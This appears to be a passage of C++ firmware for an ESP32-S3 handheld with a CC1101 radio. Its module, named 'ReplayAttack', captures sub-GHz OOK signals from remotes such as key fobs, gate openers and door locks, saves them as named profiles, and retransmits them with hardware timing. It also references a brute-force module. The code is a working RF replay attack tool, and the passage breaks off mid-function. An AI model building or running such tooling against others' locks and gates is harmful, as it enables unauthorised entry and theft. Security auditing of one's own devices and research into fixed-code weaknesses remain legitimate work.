#include "subconfig.h"
#include "shared.h"
#include "icon.h"
#include "Touchscreen.h"
#include "driver/rmt.h"  // ESP32 RMT peripheral for hardware-timed OOK transmission
#include <cstring>       // For memset()

// ==================== ESP32-DIV v2 (ESP32-S3) PIN FALLBACKS ====================
// Defined in subconfig.h; fallbacks here ensure safe S3 pins even if subconfig.h
// is not updated yet. NEVER use GPIO 25 or GPIOs 26-32 on ESP32-S3!
#ifndef CC1101_SCK_PIN
  #define CC1101_SCK_PIN   12
#endif
#ifndef CC1101_MISO_PIN
  #define CC1101_MISO_PIN  13
#endif
#ifndef CC1101_MOSI_PIN
  #define CC1101_MOSI_PIN  11
#endif
#ifndef CC1101_CS_PIN
  #define CC1101_CS_PIN    5
#endif
#ifndef CC1101_GDO0_PIN
  #define CC1101_GDO0_PIN  6   // TX data input to CC1101 (async serial mode)
#endif
#ifndef CC1101_GDO2_PIN
  #define CC1101_GDO2_PIN  3   // RX data output from CC1101 (async serial mode)
#endif

// Other devices sharing the FSPI radio bus on ESP32-DIV v2 (deselect before CC1101 use)
#ifndef NRF24_1_CSN_PIN
  #define NRF24_1_CSN_PIN  4
#endif
#ifndef NRF24_2_CSN_PIN
  #define NRF24_2_CSN_PIN  48
#endif
#ifndef NRF24_3_CSN_PIN
  #define NRF24_3_CSN_PIN  21
#endif
#ifndef SD_CS_PIN
  #define SD_CS_PIN        10
#endif

// PCF8574 button indices (P0-P7 on the expander, not ESP32 GPIOs)
#ifndef SUB_BTN_LEFT
  #define SUB_BTN_LEFT   3
  #define SUB_BTN_RIGHT  4
  #define SUB_BTN_UP     7
  #define SUB_BTN_DOWN   5
#endif

// Helper: deselect all other FSPI devices so CC1101 has clean SPI access
static void prepareRadioBusForCC1101() {
    pinMode(NRF24_1_CSN_PIN, OUTPUT);
    digitalWrite(NRF24_1_CSN_PIN, HIGH);
    pinMode(NRF24_2_CSN_PIN, OUTPUT);
    digitalWrite(NRF24_2_CSN_PIN, HIGH);
    pinMode(NRF24_3_CSN_PIN, OUTPUT);
    digitalWrite(NRF24_3_CSN_PIN, HIGH);
    pinMode(SD_CS_PIN, OUTPUT);
    digitalWrite(SD_CS_PIN, HIGH);

    SPI.end();
    delay(10);

    ELECHOUSE_cc1101.setSpiPin(CC1101_SCK_PIN, CC1101_MISO_PIN, CC1101_MOSI_PIN, CC1101_CS_PIN);
    Serial.printf("[SubGHz] FSPI ready for CC1101 (SCK=%d, MISO=%d, MOSI=%d, CS=%d, GDO0=%d, GDO2=%d)\n",
                  CC1101_SCK_PIN, CC1101_MISO_PIN, CC1101_MOSI_PIN, CC1101_CS_PIN,
                  CC1101_GDO0_PIN, CC1101_GDO2_PIN);
}

// Forward declarations for RMT functions shared across namespaces
namespace subbrute {
    extern bool rmtInitialized;
    bool initRMT();
    void deinitRMT();
    void rmtTransmit(rmt_item32_t* items, size_t numItems);
}

/*
 * ReplayAttack
 */

namespace replayat {

volatile unsigned long gdo0_interrupt_count = 0;
volatile unsigned long gdo0_last_state = 0;
void IRAM_ATTR gdo0DebugISR() {
    gdo0_interrupt_count++;
}

static constexpr int EEPROM_SIZE = 1440;
static constexpr int ADDR_VALUE = 1280;   // 4 bytes
static constexpr int ADDR_BITLEN = 1284;  // 2 bytes
static constexpr int ADDR_PROTO = 1286;   // 2 bytes
static constexpr int ADDR_FREQ = 1288;    // 4 bytes

static constexpr int SUB_SCREEN_WIDTH = 240;
static constexpr int SUB_SCREEN_HEIGHT = 320;

static bool uiDrawn = false;

static constexpr int MAX_NAME_LENGTH = 16;  // Including null terminator

const char* keyboardLayout[] = {
  "1234567890",
  "QWERTYUIOP",
  "ASDFGHJKL",
  "ZXCVBNM<-"  // '<' for backspace, '-' for clear
};

const char* randomNames[] = {
  "Signal", "Remote", "KeyFob", "GateOpener", "DoorLock",
  "RFTest", "Profile", "Control", "Switch", "Beacon"
};
const int numRandomNames = 10;
int randomNameIndex = 0;

const int keyWidth = 22;
const int keyHeight = 22;
const int keySpacing = 2;
const int yOffsetStart = 95;

static bool cursorState = true;
static unsigned long lastCursorBlink = 0;
const unsigned long cursorBlinkInterval = 500;

struct Profile {
    uint32_t frequency;
    unsigned long value;
    int bitLength;
    int protocol;
    char name[MAX_NAME_LENGTH];
};

static constexpr int PROFILE_SIZE = sizeof(Profile);
static constexpr int ADDR_PROFILE_START = 1300;
static constexpr int MAX_PROFILES = 4;  // EEPROM has 140 bytes here; each profile is 32 bytes

int profileCount = 0;

RCSwitch mySwitch = RCSwitch();
bool subghz_receive_active = false;

}  // namespace replayat

// Cleanup function for switching FROM SubGHz TO 2.4GHz modes (global scope to match subconfig.h)
void cleanupSubGHz() {
    if (replayat::subghz_receive_active) {
        replayat::mySwitch.disableReceive();
        replayat::subghz_receive_active = false;
    }

    // Uninstall RMT driver if initialized
    subbrute::deinitRMT();

    ELECHOUSE_cc1101.setSidle();
    SPI.end();
    delay(10);

    // Deselect CC1101 CSN and release GDO pins (ESP32-DIV v2 safe pins)
    pinMode(CC1101_CS_PIN, OUTPUT);
    digitalWrite(CC1101_CS_PIN, HIGH);
    pinMode(CC1101_GDO0_PIN, INPUT);
    pinMode(CC1101_GDO2_PIN, INPUT);
    Serial.println("[SubGHz] Cleanup complete - radios released for 2.4GHz");
}

namespace replayat {

arduinoFFT FFTSUB = arduinoFFT();

const uint16_t samplesSUB = 256;
const double FrequencySUB = 5000;

double attenuation_num = 10;

unsigned int sampling_period;
unsigned long micro_s;

double vRealSUB[samplesSUB];
double vImagSUB[samplesSUB];

byte red[128], green[128], blue[128];

unsigned int epochSUB = 0;
unsigned int colorcursor = 2016;

int rssi;

unsigned long receivedValue = 0;
int receivedBitLength = 0;
int receivedProtocol = 0;
const int rssi_threshold = -75;

static const uint32_t subghz_frequency_list[] = {
    300000000, 303875000, 304250000, 310000000, 315000000, 318000000,
    390000000, 418000000, 433075000, 433420000, 433920000, 434420000,
    434775000, 438900000, 868350000, 915000000, 925000000
};

int currentFrequencyIndex = 0;
int yshift = 20;

// ============================================================================
// AUTO-SCAN MODE
// ============================================================================
bool autoScanMode = false;
int autoScanIndex = 0;
unsigned long autoScanLastChange = 0;
static constexpr unsigned long AUTO_SCAN_DWELL_MS = 100;
static constexpr int AUTO_SCAN_RSSI_THRESHOLD = -60;
bool autoScanPaused = false;
unsigned long autoScanPauseTime = 0;
static constexpr unsigned long AUTO_SCAN_PAUSE_MS = 2000;
const int numFrequenciesReplay = sizeof(subghz_frequency_list) / sizeof(subghz_frequency_list[0]);

// ============================================================================
// RMT-BASED REPLAY - Hardware-timed OOK transmission
// ============================================================================
struct RCProtocol {
    uint16_t pulseLength;
    uint8_t syncHigh, syncLow;
    uint8_t zeroHigh, zeroLow;
    uint8_t oneHigh, oneLow;
    bool inverted;
};

static const RCProtocol rcProtocols[] = {
    { 0, 0, 0, 0, 0, 0, 0, false },
    { 350, 1, 31, 1, 3, 3, 1, false },
    { 650, 1, 10, 1, 2, 2, 1, false },
    { 100, 30, 71, 4, 11, 9, 6, false },
    { 380, 1, 6, 1, 3, 3, 1, false },
    { 500, 6, 14, 1, 2, 2, 1, false },
    { 450, 23, 1, 1, 2, 2, 1, true },
    { 150, 2, 62, 1, 6, 6, 1, false },
    { 200, 3, 130, 7, 16, 3, 16, false },
    { 200, 130, 7, 16, 7, 16, 3, true },
    { 365, 18, 1, 3, 1, 1, 3, true },
    { 270, 36, 1, 1, 2, 2, 1, true },
    { 320, 36, 1, 1, 2, 2, 1, true },
};
static const int NUM_RC_PROTOCOLS = sizeof(rcProtocols) / sizeof(rcProtocols[0]);

static constexpr int RMT_REPLAY_MAX_SYMBOLS = 128;
static rmt_item32_t replaySymbols[RMT_REPLAY_MAX_SYMBOLS];

int buildReplaySymbols(int protocol, unsigned long value, int bitLength) {
    if (protocol < 1 || protocol >= NUM_RC_PROTOCOLS) {
        Serial.printf("[REPLAY-RMT] Invalid protocol %d\n", protocol);
        return 0;
    }

    const RCProtocol& proto = rcProtocols[protocol];
    uint8_t highLevel = proto.inverted ? 0 : 1;
    uint8_t lowLevel = proto.inverted ? 1 : 0;

    int idx = 0;

    for (int i = bitLength - 1; i >= 0 && idx < RMT_REPLAY_MAX_SYMBOLS - 1; i--) {
        if ((value >> i) & 1) {
            replaySymbols[idx].level0 = highLevel;
            replaySymbols[idx].duration0 = proto.pulseLength * proto.oneHigh;
            replaySymbols[idx].level1 = lowLevel;
            replaySymbols[idx].duration1 = proto.pulseLength * proto.oneLow;
        } else {
            replaySymbols[idx].level0 = highLevel;
            replaySymbols[idx].duration0 = proto.pulseLength * proto.zeroHigh;
            replaySymbols[idx].level1 = lowLevel;
            replaySymbols[idx].duration1 = proto.pulseLength * proto.zeroLow;
        }
        idx++;
    }

    replaySymbols[idx].level0 = highLevel;
    replaySymbols[idx].duration0 = proto.pulseLength * proto.syncHigh;
    replaySymbols[idx].level1 = lowLevel;
    replaySymbols[idx].duration1 = proto.pulseLength * proto.syncLow;
    idx++;

    return idx;
}

bool rmtReplaySend(int protocol, unsigned long value, int bitLength, int repetitions = 10) {
    if (!::subbrute::rmtInitialized) {
        if (!::subbrute::initRMT()) {
            Serial.println("[REPLAY-RMT] RMT init failed!");
            return false;
        }
    }

    int numSymbols = buildReplaySymbols(protocol, value, bitLength);
    if (numSymbols == 0) {
        return false;
    }

    Serial.printf("[REPLAY-RMT] Sending: proto=%d, val=%lu, bits=%d, reps=%d, symbols=%d\n",
                  protocol, value, bitLength, repetitions, numSymbols);
    Serial.flush();

    for (int rep = 0; rep < repetitions; rep++) {
        ::subbrute::rmtTransmit(replaySymbols, numSymbols);
        yield();
    }

    return true;
}

void updateDisplay() {
    uiDrawn = false;

    tft.fillRect(0, 40, 240, 40, TFT_BLACK);
    tft.drawLine(0, 80, 240, 80, TFT_WHITE);

    tft.setCursor(5, 20 + yshift);
    tft.setTextColor(TFT_CYAN);
    tft.print("Freq:");
    tft.setCursor(50, 20 + yshift);
    if (autoScanMode) {
        if (autoScanPaused) {
            tft.setTextColor(ORANGE);
            tft.print("*");
        } else {
            tft.setTextColor(TFT_YELLOW);
        }
        tft.print(subghz_frequency_list[autoScanIndex] / 1000000.0, 2);
        tft.setTextColor(TFT_YELLOW);
        tft.print(" AUTO");
    } else {
        tft.setTextColor(TFT_WHITE);
        tft.print(subghz_frequency_list[currentFrequencyIndex] / 1000000.0, 2);
        tft.print(" MHz");
    }

    tft.setCursor(5, 35 + yshift);
    tft.setTextColor(TFT_CYAN);
    tft.print("Bit:");
    tft.setTextColor(TFT_WHITE);
    tft.setCursor(50, 35 + yshift);
    tft.printf("%d", receivedBitLength);

    tft.setCursor(130, 35 + yshift);
    tft.setTextColor(TFT_CYAN);
    tft.print("RSSI:");
    tft.setTextColor(TFT_WHITE);
    tft.setCursor(170, 35 + yshift);
    tft.printf("%d", ELECHOUSE_cc1101.getRssi());

    tft.setCursor(130, 20 + yshift);
    tft.setTextColor(TFT_CYAN);
    tft.print("Ptc:");
    tft.setTextColor(TFT_WHITE);
    tft.setCursor(170, 20 + yshift);
    tft.printf("%d", receivedProtocol);

    tft.setCursor(5, 50 + yshift);
    tft.setTextColor(TFT_CYAN);
    tft.print("Val:");
    tft.setTextColor(TFT_WHITE);
    tft.setCursor(50, 50 + yshift);
    tft.print(receivedValue);

    ELECHOUSE_cc1101.setSidle();
    if (autoScanMode) {
        ELECHOUSE_cc1101.setMHZ(subghz_frequency_list[autoScanIndex] / 1000000.0);
    } else {
        ELECHOUSE_cc1101.setMHZ(subghz_frequency_list[currentFrequencyIndex] / 1000000.0);
    }
    ELECHOUSE_cc1101.SetRx();
}

void drawInputField(String& inputName) {
    tft.fillRect(10, 55, 220, 25, TFT_DARKGREY);
    tft.drawRect(9, 54, 222, 27, ORANGE);
    tft.setTextColor(TFT_WHITE);
    tft.setTextSize(2);
    tft.setCursor(15, 60);
    String displayText = inputName;
    if (cursorState) {
        displayText += "|";
    }
    tft.println(displayText);
}

void drawKeyboard(String& inputName) {
    tft.fillRect(0, 37, SUB_SCREEN_WIDTH, SUB_SCREEN_HEIGHT - 37, TFT_BLACK);

    tft.setTextColor(ORANGE);
    tft.setTextSize(1);
    tft.setCursor(1, 235);
    tft.println("[!] Set a name for the saved profile.");
    tft.setCursor(23, 250);
    tft.println("(max 15 chars)");

    tft.setCursor(1, 275);
    tft.println("[!] Shuffle: Suggests random profile");
    tft.setCursor(23, 290);
    tft.println("names for your signal.");

    drawInputField(inputName);

    int yOffset = yOffsetStart;
    for (int row = 0; row < 4; row++) {
        int xOffset = 1;
        for (size_t col = 0; col < strlen(keyboardLayout[row]); col++) {
            tft.fillRect(xOffset, yOffset, keyWidth, keyHeight, TFT_DARKGREY);
            tft.setTextColor(TFT_WHITE);
            tft.setTextSize(1);
            tft.setCursor(xOffset + 6, yOffset + 5);
            tft.print(keyboardLayout[row][col]);
            xOffset += keyWidth + keySpacing;
        }
        yOffset += keyHeight + keySpacing;
    }

    tft.setTextColor(ORANGE);
    tft.setTextSize(1);
    tft.setTextDatum(MC_DATUM);

    tft.fillRoundRect(5, 195, 70, 25, 4, DARK_GRAY);
    tft.drawRoundRect(5, 195, 70, 25, 4, ORANGE);
    tft.drawString("Back", 40, 208);

    tft.fillRoundRect(85, 195, 70, 25, 4, DARK_GRAY);
    tft.drawRoundRect(85, 195, 70, 25, 4, ORANGE);
    tft.drawString("Shuffle", 120, 208);

    tft.fillRoundRect(165, 195, 70, 25, 4, DARK_GRAY);
    tft.drawRoundRect(165, 195, 70, 25, 4, ORANGE);
    tft.drawString("OK", 200, 208);

    tft.setTextDatum(TL_DATUM);
}

String getUserInputName() {
    String inputName = "";
    bool keyboardActive = true;

    drawKeyboard(inputName);

    while (keyboardActive) {
        if (millis() - lastCursorBlink >= cursorBlinkInterval) {
            cursorState = !cursorState;
            drawInputField(inputName);
            lastCursorBlink = millis();
        }

        if (ts.touched()) {
            TS_Point p = ts.getPoint();
            int x = map(p.x, TS_MINX, TS_MAXX, 0, SUB_SCREEN_WIDTH - 1);
            int y = map(p.y, TS_MAXY, TS_MINY, 0, SUB_SCREEN_HEIGHT - 1);

            int yOffset = yOffsetStart;
            for (int row = 0; row < 4; row++) {
                int xOffset = 1;
                for (size_t col = 0; col < strlen(keyboardLayout[row]); col++) {
                    if (x >= xOffset && x <= xOffset + keyWidth && y >= yOffset && y <= yOffset + keyHeight) {
                        char c = keyboardLayout[row][col];
                        tft.fillRect(xOffset, yOffset, keyWidth, keyHeight, ORANGE);
                        tft.setTextColor(TFT_WHITE);
                        tft.setTextSize(1);
                        tft.setCursor(xOffset + 6, yOffset + 5);
                        tft.print(c);
                        delay(100);
                        tft.fillRect(xOffset, yOffset, keyWidth, keyHeight, TFT_DARKGREY);
                        tft.setTextColor(TFT_WHITE);
                        tft.setCursor(xOffset + 6, yOffset + 5);
                        tft.print(c);

                        if (c == '<') {
                            if (inputName.length() > 0) {
                                inputName = inputName.substring(0, inputName.length() - 1);
                            }
                        } else if (c == '-') {
                            inputName = "";
                        } else if ((int)inputName.length() < MAX_NAME_LENGTH - 1) {
                            inputName += c;
                        }
                        drawInputField(inputName);
                        delay(200);
                    }
                    xOffset += keyWidth + keySpacing;
                }
                yOffset += keyHeight + keySpacing;
            }

            if (x >= 5 && x <= 75 && y >= 195 && y <= 220) {  // Back
                keyboardActive = false;
                inputName = "";
                tft.fillScreen(TFT_BLACK);
                updateDisplay();
            }

            if (x >= 85 && x <= 155 && y >= 195 && y <= 220) {  // Shuffle
                inputName = randomNames[randomNameIndex];
                randomNameIndex = (randomNameIndex + 1) % numRandomNames;
                drawInputField(inputName);
                delay(200);
            }

            if (x >= 165 && x <= 235 && y >= 195 && y <= 220) {  // OK
                if (inputName.length() > 0) {
                    keyboardActive = false;
                    return inputName;
                } else {
                    tft.fillRect(10, 80, 220, 10, TFT_BLACK);
                    tft.setTextColor(ORANGE);
                    tft.setTextSize(1);
                    tft.setCursor(10, 85);
                    tft.println("Name cannot be empty!");
                    tft.setTextColor(TFT_WHITE);
                    delay(500);
                    drawInputField(inputName);
                    delay(200);
                }
            }
        }
        delay(10);
        yield();
    }
    return inputName;
}

void sendSignal() {
    mySwitch.disableReceive();
    subghz_receive_active = false;
    delay(100);

    ELECHOUSE_cc1101.SetTx();

    tft.fillRect(0, 40, 240, 37, TFT_BLACK);
    tft.setCursor(10, 30 + yshift);
    tft.print("Sending (RMT)...");
    tft.setCursor(10, 40 + yshift);
    tft.print(receivedValue);

    bool success = false;
    if (receivedProtocol >= 1 && receivedProtocol < NUM_RC_PROTOCOLS) {
        success = rmtReplaySend(receivedProtocol, receivedValue, receivedBitLength, 10);
    }

    if (!success) {
        Serial.println("[REPLAY] Falling back to RCSwitch");
        ::subbrute::deinitRMT();
        mySwitch.enableTransmit(CC1101_GDO0_PIN);  // GDO0 = TX data line
        mySwitch.setProtocol(receivedProtocol);
        mySwitch.send(receivedValue, receivedBitLength);
        mySwitch.disableTransmit();
    }

    delay(500);
    tft.fillRect(0, 40, 240, 37, TFT_BLACK);
    tft.setCursor(10, 30 + yshift);
    tft.print("Done!");

    ELECHOUSE_cc1101.SetRx();
    delay(100);
    mySwitch.enableReceive(CC1101_GDO2_PIN);  // GDO2 = RX data line
    subghz_receive_active = true;

    delay(500);
    updateDisplay();
}

void do_sampling() {
    micro_s = micros();

    const float ALPHA = 0.2f;
    float ewmaRSSI = -50.0f;

    for (int i = 0; i < samplesSUB; i++) {
        int rssiSample = ELECHOUSE_cc1101.getRssi();
        rssiSample += 100;

        ewmaRSSI = (ALPHA * rssiSample) + ((1.0f - ALPHA) * ewmaRSSI);

        vRealSUB[i] = ewmaRSSI * 2.0;
        vImagSUB[i] = 1.0;

        while (micros() < micro_s + sampling_period) {}
        micro_s += sampling_period;
    }

    double mean = 0;
    for (uint16_t i = 0; i < samplesSUB; i++) {
        mean += vRealSUB[i];
    }
    mean /= samplesSUB;
    for (uint16_t i = 0; i < samplesSUB; i++) {
        vRealSUB[i] -= mean;
    }

    micro_s = micros();

    FFTSUB.Windowing(vRealSUB, samplesSUB, FFT_WIN_TYP_HAMMING, FFT_FORWARD);
    FFTSUB.Compute(vRealSUB, vImagSUB, samplesSUB, FFT_FORWARD);
    FFTSUB.ComplexToMagnitude(vRealSUB, vImagSUB, samplesSUB);

    unsigned int left_x = 120;
    unsigned int graph_y_offset = 81;
    int max_k = 0;

    for (int j = 0; j < (samplesSUB >> 1); j++) {
        int k = vRealSUB[j] / attenuation_num;
        if (k > max_k) max_k = k;
        if (k > 127) k = 127;
        if (k < 0) k = 0;

        unsigned int color = (red[k] << 11) | (green[k] << 5) | blue[k];
        tft.drawPixel(left_x + j, epochSUB + graph_y_offset, color);
        tft.drawPixel(left_x - j, epochSUB + graph_y_offset, color);
    }

    double tattenuation = max_k / 127.0;
    if (tattenuation > attenuation_num) {
        attenuation_num = tattenuation;
    }

    delay(10);
}

void readProfileCount() {
    EEPROM.get(ADDR_PROFILE_START - sizeof(int), profileCount);
    if (profileCount > MAX_PROFILES || profileCount < 0) {
        profileCount = 0;
    }
}

void saveProfile() {
    readProfileCount();

    if (profileCount < MAX_PROFILES) {
        String customName = getUserInputName();
        if (customName.length() == 0) {
            return;
        }

        tft.setTextSize(1);

        Profile newProfile;
        newProfile.frequency = subghz_frequency_list[currentFrequencyIndex];
        newProfile.value = receivedValue;
        newProfile.bitLength = receivedBitLength;
        newProfile.protocol = receivedProtocol;
        strncpy(newProfile.name, customName.c_str(), MAX_NAME_LENGTH - 1);
        newProfile.name[MAX_NAME_LENGTH - 1] = '\0';

        int addr = ADDR_PROFILE_START + (profileCount * PROFILE_SIZE);
        EEPROM.put(addr, newProfile);
        EEPROM.commit();

        profileCount++;

        EEPROM.put(ADDR_PROFILE_START - sizeof(int), profileCount);
        EEPROM.commit();

        tft.fillScreen(TFT_BLACK);
        tft.setCursor(10, 30 + yshift);
        tft.print("Profile saved!");
        tft.setCursor(10, 40 + yshift);
        tft.print("Name: ");
        tft.print(newProfile.name);
        tft.setCursor(10, 50 + yshift);
        tft.print("Profiles saved: ");
        tft.println(profileCount);
    } else {
        tft.fillScreen(TFT_BLACK);
        tft.setCursor(10, 30 + yshift);
        tft.print("Profile storage full!");
    }

    delay(2000);
    updateDisplay();
    float currentBatteryVoltage = readBatteryVoltage();
    drawStatusBar(currentBatteryVoltage, false);
}

void loadProfileCount() {
    EEPROM.get(ADDR_PROFILE_START - 4, profileCount);
    if (profileCount > MAX_PROFILES || profileCount < 0) {
        profileCount = 0;
    }
}

void runUI() {
    static constexpr int STATUS_BAR_Y_OFFSET = 20;
    static constexpr int STATUS_BAR_HEIGHT = 16;
    static constexpr int ICON_SIZE = 16;
    static constexpr int ICON_NUM = 5;

    static int iconX[ICON_NUM] = {90, 130, 170, 210, 10};
    static int iconY = STATUS_BAR_Y_OFFSET;

    static const unsigned char* icons[ICON_NUM] = {
        bitmap_icon_sort_up_plus,
        bitmap_icon_sort_down_minus,
        bitmap_icon_antenna,
        bitmap_icon_floppy,
        bitmap_icon_go_back
    };

    if (!uiDrawn) {
        tft.drawLine(0, 19, 240, 19, TFT_WHITE);
        tft.fillRect(0, STATUS_BAR_Y_OFFSET, SUB_SCREEN_WIDTH, STATUS_BAR_HEIGHT, DARK_GRAY);

        for (int i = 0; i < ICON_NUM; i++) {
            if (icons[i] != NULL) {
                tft.drawBitmap(iconX[i], iconY, icons[i], ICON_SIZE, ICON_SIZE, TFT_WHITE);
            }
        }
        tft.drawLine(0, STATUS_BAR_Y_OFFSET + STATUS_BAR_HEIGHT, SUB_SCREEN_WIDTH, STATUS_BAR_Y_OFFSET + STATUS_BAR_HEIGHT, ORANGE);
        uiDrawn = true;
    }

    static unsigned long lastAnimationTime = 0;
    static int animationState = 0;
    static int activeIcon = -1;

    if (animationState > 0 && millis() - lastAnimationTime >= 150) {
        if (animationState == 1) {
            tft.drawBitmap(iconX[activeIcon], iconY, icons[activeIcon], ICON_SIZE, ICON_SIZE, TFT_WHITE);
            animationState = 2;

            switch (activeIcon) {
                case 0:  // Frequency UP
                    if (autoScanMode) {
                        autoScanMode = false;
                        autoScanPaused = false;
                        currentFrequencyIndex = 0;
                    } else if (currentFrequencyIndex >= numFrequenciesReplay - 1) {
                        autoScanMode = true;
                        autoScanIndex = 0;
                        autoScanLastChange = millis();
                        autoScanPaused = false;
                    } else {
                        currentFrequencyIndex++;
                    }
                    ELECHOUSE_cc1101.setSidle();
                    ELECHOUSE_cc1101.setMHZ(subghz_frequency_list[autoScanMode ? autoScanIndex : currentFrequencyIndex] / 1000000.0);
                    ELECHOUSE_cc1101.SetRx();
                    EEPROM.put(ADDR_FREQ, currentFrequencyIndex);
                    EEPROM.commit();
                    updateDisplay();
                    break;
                case 1:  // Frequency DOWN
                    if (autoScanMode) {
                        autoScanMode = false;
                        autoScanPaused = false;
                        currentFrequencyIndex = numFrequenciesReplay - 1;
                    } else if (currentFrequencyIndex <= 0) {
                        autoScanMode = true;
                        autoScanIndex = 0;
                        autoScanLastChange = millis();
                        autoScanPaused = false;
                    } else {
                        currentFrequencyIndex--;
                    }
                    ELECHOUSE_cc1101.setSidle();
                    ELECHOUSE_cc1101.setMHZ(subghz_frequency_list[autoScanMode ? autoScanIndex : currentFrequencyIndex] / 1000000.0);
                    ELECHOUSE_cc1101.SetRx();
                    EEPROM.put(ADDR_FREQ, currentFrequencyIndex);
                    EEPROM.commit();
                    updateDisplay();
                    break;
                case 2:
                    sendSignal();
                    break;
                case 3:
                    saveProfile();
                    break;
                case 4:  // Back
                    feature_exit_requested = true;
                    cleanupSubGHz();
                    setupTouchscreen();
                    break;
            }
        } else if (animationState == 2) {
            animationState = 0;
            activeIcon = -1;
        }
        lastAnimationTime = millis();
    }

    static unsigned long lastTouchCheck = 0;
    const unsigned long touchCheckInterval = 50;

    if (millis() - lastTouchCheck >= touchCheckInterval) {
        if (ts.touched() && feature_active) {
            TS_Point p = ts.getPoint();
            int x = ::map(p.x, TS_MINX, TS_MAXX, 0, SUB_SCREEN_WIDTH - 1);
            int y = ::map(p.y, TS_MAXY, TS_MINY, 0, SUB_SCREEN_HEIGHT - 1);

            if (y > STATUS_BAR_Y_OFFSET && y < STATUS_BAR_Y_OFFSET + STATUS_BAR_HEIGHT) {
                for (int i = 0; i < ICON_NUM; i++) {
                    if (x > iconX[i] && x < iconX[i] + ICON_SIZE) {
                        if (icons[i] != NULL && animationState == 0) {
                            tft.drawBitmap(iconX[i], iconY, icons[i], ICON_SIZE, ICON_SIZE, TFT_BLACK);
                            animationState = 1;
                            activeIcon = i;
                            lastAnimationTime = millis();
                        }
                        break;
                    }
                }
            }
        }
        lastTouchCheck = millis();
    }
}

void ReplayAttackSetup() {
    prepareRadioBusForCC1101();

    tft.fillScreen(TFT_BLACK);
    tft.setRotation(2);

    setupTouchscreen();

    EEPROM.begin(EEPROM_SIZE);
    readProfileCount();
    EEPROM.get(ADDR_VALUE, receivedValue);
    EEPROM.get(ADDR_BITLEN, receivedBitLength);
    EEPROM.get(ADDR_PROTO, receivedProtocol);
    EEPROM.get(ADDR_FREQ, currentFrequencyIndex);

    if (receivedBitLength < 1 || receivedBitLength > 64) {
        Serial.printf("[EEPROM] Invalid bitLength %d, resetting to 0\n", receivedBitLength);
        receivedBitLength = 0;
        receivedValue = 0;
    }
    if (receivedProtocol < 0 || receivedProtocol > 12) {
        Serial.printf("[EEPROM] Invalid protocol %d, resetting to 0\n", receivedProtocol);
        receivedProtocol = 0;
    }
    if (currentFrequencyIndex < 0 || currentFrequencyIndex >= numFrequenciesReplay) {
        Serial.printf("[EEPROM] Invalid freq index %d, resetting to 0\n", currentFrequencyIndex);
        currentFrequencyIndex = 0;
    }

    // GDO0 = TX data input to CC1101, GDO2 = RX data output from CC1101
    ELECHOUSE_cc1101.setGDO(CC1101_GDO0_PIN, CC1101_GDO2_PIN);
    Serial.printf("[CC1101] GDO pins: GDO0=%d (TX-OUTPUT), GDO2=%d (RX-INPUT)\n",
                  CC1101_GDO0_PIN, CC1101_GDO2_PIN);

    ELECHOUSE_cc1101.Init();

    Serial.println("\n========== CC1101 DIAGNOSTIC ==========");
    if (ELECHOUSE_cc1101.getCC1101()) {
        Serial.println("[CC1101] DETECTED - Chip is responding!");
    } else {
        Serial.println("[CC1101] NOT DETECTED - Check SPI wiring!");
    }
    Serial.printf("[CC1101] Frequency Index: %d\n", currentFrequencyIndex);
    Serial.printf("[CC1101] Saved Freq: %.2f MHz\n", subghz_frequency_list[currentFrequencyIndex] / 1000000.0);

    ELECHOUSE_cc1101.setCCMode(0);
    ELECHOUSE_cc1101.setModulation(2);  // ASK/OOK
    ELECHOUSE_cc1101.setMHZ(subghz_frequency_list[currentFrequencyIndex] / 1000000.0);
    ELECHOUSE_cc1101.setRxBW(812.50);
    ELECHOUSE_cc1101.SetRx();

    delay(50);
    int testRssi = ELECHOUSE_cc1101.getRssi();
    byte mode = ELECHOUSE_cc1101.getMode();
    Serial.printf("[CC1101] Initial RSSI: %d dBm, Mode: %d (should be 2=RX)\n", testRssi, mode);

    byte iocfg0 = ELECHOUSE_cc1101.SpiReadReg(0x02);
    byte iocfg2 = ELECHOUSE_cc1101.SpiReadReg(0x00);
    byte pktctrl0 = ELECHOUSE_cc1101.SpiReadReg(0x08);
    Serial.printf("[CC1101] IOCFG0=0x%02X (need 0x0D), IOCFG2=0x%02X, PKTCTRL0=0x%02X (need 0x32)\n",
                  iocfg0, iocfg2, pktctrl0);
    if (iocfg0 != 0x0D) {
        Serial.println("[CC1101] ERROR: IOCFG0 wrong! Forcing to 0x0D...");
        ELECHOUSE_cc1101.SpiWriteReg(0x02, 0x0D);
        ELECHOUSE_cc1101.SetRx();
    }

    Serial.printf("[CC1101] Pin %d (GDO2/RX) state: %d\n", CC1101_GDO2_PIN, digitalRead(CC1101_GDO2_PIN));
    Serial.println("========================================\n");

    mySwitch.enableReceive(CC1101_GDO2_PIN);
    subghz_receive_active = true;
    mySwitch.enableTransmit(CC1101_GDO0_PIN);
    Serial.printf("[RCSwitch] RX on GDO2=GPIO%d, TX on GDO0=GPIO%d\n", CC1101_GDO2_PIN, CC1101_GDO0_PIN);

    pcf.pinMode(SUB_BTN_LEFT, INPUT_PULLUP);
    pcf.pinMode(SUB_BTN_RIGHT, INPUT_PULLUP);
    pcf.pinMode(SUB_BTN_UP, INPUT_PULLUP);
    pcf.pinMode(SUB_BTN_DOWN, INPUT_PULLUP);

    sampling_period = round(1000000.0 * (1.0 / FrequencySUB));

    for (int i = 0; i < 32; i++) {
        red[i] = i / 2;
        green[i] = 0;
        blue[i] = i;
    }
    for (int i = 32; i < 64; i++) {
        red[i] = i / 2;
        green[i] = 0;
        blue[i] = 63 - i;
    }
    for (int i = 64; i < 96; i++) {
        red[i] = 31;
        green[i] = (i - 64) * 2;
        blue[i] = 0;
    }
    for (int i = 96; i < 128; i++) {
        red[i] = 31;
        green[i] = 63;
        blue[i] = i - 96;
    }

    float currentBatteryVoltage = readBatteryVoltage();
    drawStatusBar(currentBatteryVoltage, false);

    // On-screen CC1101 diagnostic
    tft.fillRect(0, 100, 240, 120, TFT_BLACK);
    tft.setTextSize(1);
    tft.setCursor(10, 110);
    tft.setTextColor(TFT_YELLOW);
    tft.println("=== CC1101 DIAGNOSTIC ===");

    tft.setCursor(10, 125);
    if (ELECHOUSE_cc1101.getCC1101()) {
        tft.setTextColor(TFT_YELLOW);
        tft.println("CC1101: DETECTED");
    } else {
        tft.setTextColor(ORANGE);
        tft.println("CC1101: NOT DETECTED!");
    }

    tft.setCursor(10, 140);
    tft.setTextColor(TFT_WHITE);
    tft.printf("Freq Idx: %d", currentFrequencyIndex);

    tft.setCursor(10, 155);
    tft.printf("Freq: %.2f MHz", subghz_frequency_list[currentFrequencyIndex] / 1000000.0);

